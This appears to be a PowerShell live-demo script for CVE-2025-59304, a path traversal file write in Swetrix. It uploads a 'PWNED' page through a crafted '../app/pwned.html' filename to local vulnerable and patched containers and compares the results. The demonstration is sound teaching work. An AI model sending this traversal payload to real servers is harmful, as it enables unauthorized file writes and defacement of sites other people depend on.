# EP2 — CVE-2025-59304 live demo
# Authors: Rafael Lombardi, Bianca Galvao, Felipe Cordeiro
# Based on DepthFirst Security public analysis

$ts = Get-Date -Format "HHmmss"
$DelaySeconds = 5   # browser auto-open delay after each attack

# ── Payload: attacker HTML that gets written into /app/ ──────────
$html = @"
<!DOCTYPE html>
<html><head>
<meta charset="utf-8">
<title>PWNED</title>
</head>
<body style="font-family:monospace;background:#111;color:#f33;text-align:center;margin-top:180px">
  <h1 style="font-size:96px;margin:0">YOU HAVE BEEN PWNED</h1>
  <p style="font-size:28px;color:#eee">CVE-2025-59304 - arbitrary file write via path traversal</p>
  <p style="font-size:20px;color:#888">Written to: /app/pwned.html (escaped /tmp via ../)</p>
</body></html>
"@
$html | Out-File -FilePath pwned.html -Encoding ascii -NoNewline
# ════════════════════════════════════════════════════════════════
# PHASE 1 — VULNERABLE :8080
# ════════════════════════════════════════════════════════════════
Write-Host "`n=== [1] VULNERABLE :8080 ===" -ForegroundColor Yellow
Invoke-RestMethod -Method Post "http://127.0.0.1:8080/lab/cdn-fail?enabled=1" | Out-Null
curl.exe -sS -X POST "http://127.0.0.1:8080/extensions" `
  -F "file=@pwned.html;filename=legit.html" `
  -F "filename=../app/pwned.html"
Write-Host ""
docker exec swetrix-vulnerable-50b23bbdf sh -c "ls -la /app/pwned.html"
# countdown → auto-open in browser
Write-Host ""
5..1 | ForEach-Object {
  Write-Host "`r--- Browser opening in $_... " -ForegroundColor Cyan -NoNewline
  Start-Sleep -Seconds 1
}
Write-Host "`r--- Browser opening NOW          " -ForegroundColor Green
Start-Sleep -Milliseconds 300
Start-Process "http://127.0.0.1:8080/pwned.html?t=$ts"
# ⏸ ── PAUSE: explain the impact while PWNED is on screen ──────
Write-Host ""
Write-Host "================================================================" -ForegroundColor Magenta
Write-Host "  VULNERABLE SIDE IS NOW SERVING ATTACKER HTML TO ANY VISITOR" -ForegroundColor Magenta
Write-Host "  Point at the browser. Explain the impact. Then press Enter" -ForegroundColor Magenta
Write-Host "  to run the SAME attack against the PATCHED container." -ForegroundColor Magenta
Write-Host "================================================================" -ForegroundColor Magenta
Read-Host "`nPress ENTER to continue to the patched version"
# ════════════════════════════════════════════════════════════════
# PHASE 2 — PATCHED :8081
# ════════════════════════════════════════════════════════════════
Write-Host "`n=== [2] PATCHED :8081 (same payload) ===" -ForegroundColor Green
Invoke-RestMethod -Method Post "http://127.0.0.1:8081/lab/cdn-fail?enabled=1" | Out-Null
curl.exe -sS -X POST "http://127.0.0.1:8081/extensions" `
  -F "file=@pwned.html;filename=legit.html" `
  -F "filename=../app/pwned.html"
Write-Host ""
docker exec swetrix-patched-7d8b972 sh -c "test -f /app/pwned.html && echo LEAKED || echo 'NOT FOUND -> patch worked'"
Write-Host ""
docker exec swetrix-patched-7d8b972 sh -c "ls -lt /tmp/*.html 2>/dev/null | head -3"
# countdown → auto-open in browser (should stay 404)
Write-Host ""
5..1 | ForEach-Object {
  Write-Host "`r--- Browser opening in $_... " -ForegroundColor Cyan -NoNewline
  Start-Sleep -Seconds 1
}
Write-Host "`r--- Browser opening NOW          " -ForegroundColor Green
Start-Sleep -Milliseconds 300
Start-Process "http://127.0.0.1:8081/pwned.html?t=$ts"
Write-Host ""
Write-Host "================================================================" -ForegroundColor Green
Write-Host "  SAME ATTACK, PATCHED CONTAINER: 404 - the page never exists" -ForegroundColor Green
Write-Host "================================================================" -ForegroundColor Green

# ════════════════════════════════════════════════════════════════
# reset lab toggle for repeated runs
# ════════════════════════════════════════════════════════════════
Invoke-RestMethod -Method Post "http://127.0.0.1:8080/lab/cdn-fail?enabled=0" | Out-Null
Invoke-RestMethod -Method Post "http://127.0.0.1:8081/lab/cdn-fail?enabled=0" | Out-Null